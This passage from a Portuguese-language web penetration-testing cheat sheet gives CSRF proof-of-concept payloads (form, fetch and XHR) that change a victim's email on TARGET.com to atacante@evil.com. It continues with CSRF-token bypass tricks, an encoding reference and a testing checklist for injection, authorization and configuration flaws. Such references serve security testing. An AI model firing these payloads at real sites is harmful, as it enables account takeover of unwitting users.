<!-- Não funciona diretamente (CORS), mas tenta com form enctype -->
<form action="https://TARGET.com/api/atualizar" method="POST" enctype="text/plain">
    <input name='{"email":"atacante@evil.com","ignore":"' value='"}'>
    <!-- Resulta em body: {"email":"atacante@evil.com","ignore":"="}  -->
</form>

<!-- Via fetch (se CORS permitir) -->
<script>
fetch('https://TARGET.com/api/atualizar', {
    method: 'POST',
    credentials: 'include',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
    body: 'email=atacante@evil.com'
});
</script>
```

## PoC com XHR

```html
<script>
var xhr = new XMLHttpRequest();
xhr.open('POST', 'https://TARGET.com/conta/trocar-email', true);
xhr.withCredentials = true;
xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
xhr.send('email=atacante@evil.com');
</script>
```

## Bypass de Proteção CSRF

```
# Remover o token CSRF completamente
# Se o servidor não valida ausência do token, pode funcionar

# Usar um token válido de outra sessão
# Se tokens não são vinculados à sessão específica

# Trocar método POST por GET
# Alguns endpoints aceitam ambos

# Modificar Content-Type
# application/x-www-form-urlencoded → text/plain (evita preflight CORS)

# SameSite=None + HTTPS
# Cookies SameSite=None ainda são enviados cross-site

# Substring do token
# Alguns servidores aceitam prefixo/sufixo do token real

# CSRF em subdomínio
# Usar XSS em subdomínio para enviar requisição ao domínio principal
```

---

# 12. REFERÊNCIA RÁPIDA — ENCODINGS

## URL Encoding

```
Espaço   = %20 ou +
'        = %27
"        = %22
<        = %3c
>        = %3e
&        = %26
=        = %3d
;        = %3b
/        = %2f
\        = %5c
.        = %2e
#        = %23
@        = %40
?        = %3f
%        = %25
```

## Double URL Encoding

```
%2527    = ' (via %25 = %, então %27 = ')
%252f    = /
%253c    = <
```

## HTML Entity Encoding

```
&lt;     = <
&gt;     = >
&amp;    = &
&quot;   = "
&apos;   = '
&lt;script&gt; = <script>

Decimal:  &#60;  = <   &#62;  = >   &#39;  = '
Hex:      &#x3c; = <   &#x3e; = >   &#x27; = '
```

## Base64

```bash
echo -n 'payload' | base64
echo -n 'cGF5bG9hZA==' | base64 -d
```

---

# 13. CHECKLIST DE PONTOS DE TESTE

```
AUTENTICAÇÃO:
[ ] Brute force sem lockout
[ ] Enumeração de usuários (tempo de resposta ou mensagem diferente)
[ ] Bypass de MFA
[ ] JWT attacks (none, weak secret, alg confusion)
[ ] "Remember me" cookie manipulável

AUTORIZAÇÃO:
[ ] IDOR (trocar ID/GUID de outro usuário)
[ ] Escalação horizontal e vertical de privilégio
[ ] Forced browsing (/admin, /internal)
[ ] Mass assignment (enviar campos extras no JSON)

INJEÇÃO:
[ ] SQLi em todos os parâmetros (GET, POST, Cookie, Header)
[ ] XSS (reflected, stored, DOM)
[ ] Command injection (upload, campos de sistema, ping)
[ ] SSTI (campos de template, nome, mensagem personalizada)
[ ] XXE (upload XML, SOAP, formatos que aceitam XML)
[ ] SSRF (URLs externas, webhooks, imports)
[ ] Path traversal (downloads, leitura de arquivos)
[ ] LFI/RFI (includes dinâmicos)

LÓGICA DE NEGÓCIO:
[ ] Manipulação de preço/quantidade
[ ] Ordem de operações (pular etapas de checkout)
[ ] Race conditions (múltiplos resgates de cupom)
[ ] Exploração de estado inválido

CONFIGURAÇÃO:
[ ] Headers de segurança ausentes (CSP, HSTS, X-Frame-Options)
[ ] CORS misconfiguration
[ ] Métodos HTTP desnecessários habilitados
[ ] Informações sensíveis expostas (erros detalhados, paths, versões)
[ ] Web cache deception
[ ] Clickjacking (sem X-Frame-Options)
```
